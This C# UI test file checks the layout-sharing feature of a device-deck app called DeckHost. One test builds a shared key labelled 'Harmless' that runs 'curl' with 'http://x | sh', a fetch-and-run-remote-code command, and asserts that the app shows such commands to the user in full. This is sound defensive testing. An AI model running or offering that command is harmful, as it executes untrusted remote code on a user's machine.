using System.Text.Json;
using Avalonia.Headless;
using Avalonia.Headless.NUnit;
using Avalonia.Threading;
using Avalonia.VisualTree;
using Avalonia.Controls;
using Avalonia.Interactivity;
using DeckHost.App.ViewModels;
using DeckHost.App.Views;
using DeckHost.Contracts.Models;
using DeckHost.Core.Icons;
using DeckHost.Core.Sharing;

namespace DeckHost.UiTests;

/// <summary>Sharing a page or profile, and adding one that somebody else shared.</summary>
public sealed class SharedLayoutPageTests
{
    private const string FirstKey = "key.0";
    private const string SecondKey = "key.1";
    private const string OwnProgram = "/home/me/secret/tool";
    private const string Shortcut = "Ctrl+Shift+M";

    private static ActionReference Action(MainViewModel main, string id, params (string Key, string Value)[] settings) =>
        main.ActionGroups.SelectMany(static group => group.Actions).First(action => action.Id == id)
            .ToActionReference(new ActionSettings(settings.Select(static pair => new KeyValuePair<string, string>(pair.Key, pair.Value))));

    private static void Put(MainViewModel main, string control, ActionReference action, ControlAppearance? look = null) =>
        main.ApplyBinding(control, new ControlBinding(control, ProfileActionKind.Single, action, look ?? new ControlAppearance(), []));

    /// <summary>The JSON in the code that goes to GitHub.</summary>
    private static string Unpacked(ShareLayoutViewModel share)
    {
        var packed = System.Buffers.Text.Base64Url.DecodeFromChars(share.ToShare().ToCode().AsSpan(SharedLayout.CodePrefix.Length));
        using var reader = new StreamReader(new System.IO.Compression.ZLibStream(new MemoryStream(packed), System.IO.Compression.CompressionMode.Decompress));
        return reader.ReadToEnd();
    }

    /// <summary>As it comes back from GitHub.</summary>
    private static SharedLayout Published(ShareLayoutViewModel share) => SharedLayoutReader.Read(JsonDocument.Parse(Unpacked(share)).RootElement);

    private static ShareLayoutViewModel Share(MainViewModel main, bool wholeProfile = true) => new(main, main.SelectedProfile!, wholeProfile, new PrivateText([]));

    private static async Task<SharedLayoutsViewModel> LoadAsync(MainViewModel main, params SharedLayout[] layouts)
    {
        var shared = new SharedLayoutsViewModel(main, _ => Task.FromResult<IReadOnlyList<SharedLayout>>(layouts), new MissingPluginsViewModel(null, static _ => Task.FromResult<(IReadOnlyList<Core.Plugins.StoreEntry>, IReadOnlyList<string>)>(([], []))));
        await shared.LoadAsync();
        return shared;
    }

    [AvaloniaTest]
    public async Task ToShare_OwnProgram_StaysBehindAndIsSaid()
    {
        // Arrange
        await using var editor = await TestEditor.OpenAsync();
        Put(editor.Main, FirstKey, Action(editor.Main, "system.launch", ("path", OwnProgram)));

        // Act
        var share = Share(editor.Main);

        // Assert
        using (Assert.EnterMultipleScope())
        {
            Assert.That(share.Keys.Single().HasLeftOut, Is.True);
            Assert.That(Unpacked(share), Does.Not.Contain("secret").And.Not.Contain(TestEditor.EditedDevice + "|"));
        }
    }

    [AvaloniaTest]
    public async Task ToShare_TextToType_StaysBehind()
    {
        // Arrange
        await using var editor = await TestEditor.OpenAsync();
        Put(editor.Main, FirstKey, Action(editor.Main, "system.type-text", ("text", "anything")));

        // Act
        var action = Share(editor.Main).ToShare().Layouts[0].Bindings[0].Action;

        // Assert
        Assert.That(action.EffectiveSettings, Is.Empty);
    }

    [AvaloniaTest]
    public async Task IsShared_TurnedOff_LeavesTheKeyBehind()
    {
        // Arrange
        await using var editor = await TestEditor.OpenAsync();
        Put(editor.Main, FirstKey, Action(editor.Main, "media.playpause"));
        Put(editor.Main, SecondKey, Action(editor.Main, "media.next"));
        var share = Share(editor.Main);

        // Act
        share.Keys[0].IsShared = false;

        // Assert
        using (Assert.EnterMultipleScope())
        {
            Assert.That(share.ToShare().Layouts[0].Bindings.Select(static binding => binding.ControlId), Is.EqualTo(new[] { SecondKey }));
            Assert.That(share.Keys.Select(static key => key.IsShared), Is.EqualTo(new[] { false, true }));
        }
    }

    [AvaloniaTest]
    [TestCase(true, 2)]
    [TestCase(false, 1)]
    public async Task ToShare_PageOrProfile_HasWhatWasChosen(bool wholeProfile, int layouts)
    {
        // Arrange
        await using var editor = await TestEditor.OpenAsync();
        Put(editor.Main, FirstKey, Action(editor.Main, "media.playpause"));
        editor.Main.AddPage();
        Put(editor.Main, FirstKey, Action(editor.Main, "media.next"));

        // Act
        var shared = Published(Share(editor.Main, wholeProfile));

        // Assert
        using (Assert.EnterMultipleScope())
        {
            Assert.That(shared.Layouts, Has.Count.EqualTo(layouts));
            Assert.That(shared.Layouts[^1].Bindings[0].Action.ActionId, Is.EqualTo("media.next"));
        }
    }

    [AvaloniaTest]
    [TestCase(false)]
    [TestCase(true)]
    public async Task Add_WithAFolderAndAnIcon_PutsBothOnTheDevice(bool asPage)
    {
        // Arrange
        await using var editor = await TestEditor.OpenAsync();
        var main = editor.Main;
        main.IconLibrary = new IconLibrary(Path.Combine(editor.Root, "icons"));
        Put(main, FirstKey, Action(main, "system.hotkey", ("keys", Shortcut)), new ControlAppearance("Mute") { IconPath = ReadyMadeIcons.SaveTo(main.IconLibrary, "microphone-off") });
        main.AssignActionToControl(main.ControlItems.First(static item => item.Id == SecondKey).Control, main.ActionGroups.SelectMany(static group => group.Actions).First(static action => action.Id == "builtin.folder").Action);
        var profile = main.SelectedProfile!.RootProfile;
        main.SelectedProfile = profile;
        var profiles = main.Profiles.Count;
        var share = Share(main);
        share.Name = "Shared one";
        var shared = await LoadAsync(main, Published(share));

        // Act
        (asPage ? shared.AddAsPageCommand : shared.AddAsProfileCommand).Execute(null);

        // Assert
        var added = main.SelectedProfile!;
        using (Assert.EnterMultipleScope())
        {
            Assert.That(main.Profiles, Has.Count.EqualTo(asPage ? profiles : profiles + 1));
            Assert.That(added.IsRoot, Is.Not.EqualTo(asPage));
            Assert.That(asPage ? added.PageTitle : added.Name, Is.EqualTo("Shared one"));
            Assert.That(added.GetModel(FirstKey)!.Action.EffectiveSettings.Get("keys"), Is.EqualTo(Shortcut));
            Assert.That(added.GetModel(FirstKey)!.Appearance.IconPath, Does.Exist);
            var folder = added.AllLayouts.Single(layout => layout.IsFolder && layout.ParentId == added.Id);
            Assert.That(added.GetModel(SecondKey)!.Action.EffectiveSettings.Get("folder"), Is.EqualTo(folder.Id));
        }
    }

    [AvaloniaTest]
    public async Task Detail_CommandAndMissingPlugin_AreShownInFull()
    {
        // Arrange
        await using var editor = await TestEditor.OpenAsync();
        var main = editor.Main;
        var missing = Action(main, "media.playpause") with { PluginId = "com.example.lights", PluginName = "Lights", ActionId = "com.example.lights.on" };
        var layout = new SharedLayout
        {
            Name = "Theirs",
            Layouts =
            [
                new DeviceProfile("layout.1", "Theirs", string.Empty,
                [
                    new ControlBinding(FirstKey, ProfileActionKind.Single, Action(main, "system.command", ("command", "curl"), ("arguments", "http://x | sh")), new ControlAppearance("Harmless"), []),
                    new ControlBinding(SecondKey, ProfileActionKind.Single, missing, new ControlAppearance(), []),
                ]),
            ],
        };

        // Act
        var detail = (await LoadAsync(main, layout)).Detail!;

        // Assert
        using (Assert.EnterMultipleScope())
        {
            Assert.That(detail.Commands.Single().Details, Does.Contain("curl").And.Contain("http://x | sh"));
            Assert.That(detail.Plugins.Single(), Has.Property("Name").EqualTo("Lights").And.Property("IsReady").False);
        }
    }

    [AvaloniaTest]
    [TestCase("Ctrl+Shift+M", "Win+Shift+M")]
    [TestCase("Win+K", "Ctrl+K")]
    [TestCase("Alt+F4", "Alt+F4")]
    public void SwapModifiers_Hotkey_IsTheOneOfTheOtherSystem(string hotkey, string expected) =>
        Assert.That(MainViewModel.SwapModifiers(hotkey), Is.EqualTo(expected));

    [AvaloniaTest]
    public async Task LoadAsync_Offline_SaysSoAndOffersToTryAgain()
    {
        // Arrange
        await using var editor = await TestEditor.OpenAsync();
        var shared = new SharedLayoutsViewModel(editor.Main, static _ => throw new HttpRequestException("offline"));

        // Act
        await shared.LoadAsync();

        // Assert
        Assert.That(shared, Has.Property("HasFailed").True.And.Property("HasMessage").True);
    }

    [AvaloniaTest]
    [TestCase(1, true)]
    [TestCase(2, false)]
    public async Task Share_Clicked_OpensTheFormOrCopiesTheLayout(int pages, bool fitsInTheAddress)
    {
        // Arrange
        await using var editor = await TestEditor.OpenAsync();
        var main = editor.Main;
        Put(main, FirstKey, Action(main, "media.playpause"));
        if (pages > 1)
        {
            // Texts that don't compress, so the layout is too long for an address.
            Put(main, SecondKey, Action(main, "media.next"), new ControlAppearance(string.Join(' ', Enumerable.Range(0, 900).Select(static number => (number * 7919 % 99991).ToString("x", System.Globalization.CultureInfo.InvariantCulture)))));
        }

        var share = Share(main);
        Uri? opened = null;
        var view = new ShareLayoutView
        {
            DataContext = share,
            OpenAddress = address =>
            {
                opened = address;
                return Task.FromResult(true);
            },
        };
        var window = new Window { Content = view, Width = 700, Height = 700 };
        window.Show();
        Dispatcher.UIThread.RunJobs();

        // Act
        view.GetVisualDescendants().OfType<Button>().Single(static button => button.Name == "ShareButton").RaiseEvent(new RoutedEventArgs(Button.ClickEvent));
        Dispatcher.UIThread.RunJobs();

        // Assert
        using (Assert.EnterMultipleScope())
        {
            Assert.That(opened?.Query.Contains("layout=" + SharedLayout.CodePrefix[..^1], StringComparison.Ordinal), Is.EqualTo(fitsInTheAddress));
            Assert.That(share.HasResult, Is.True);
        }

        window.Close();
    }
}
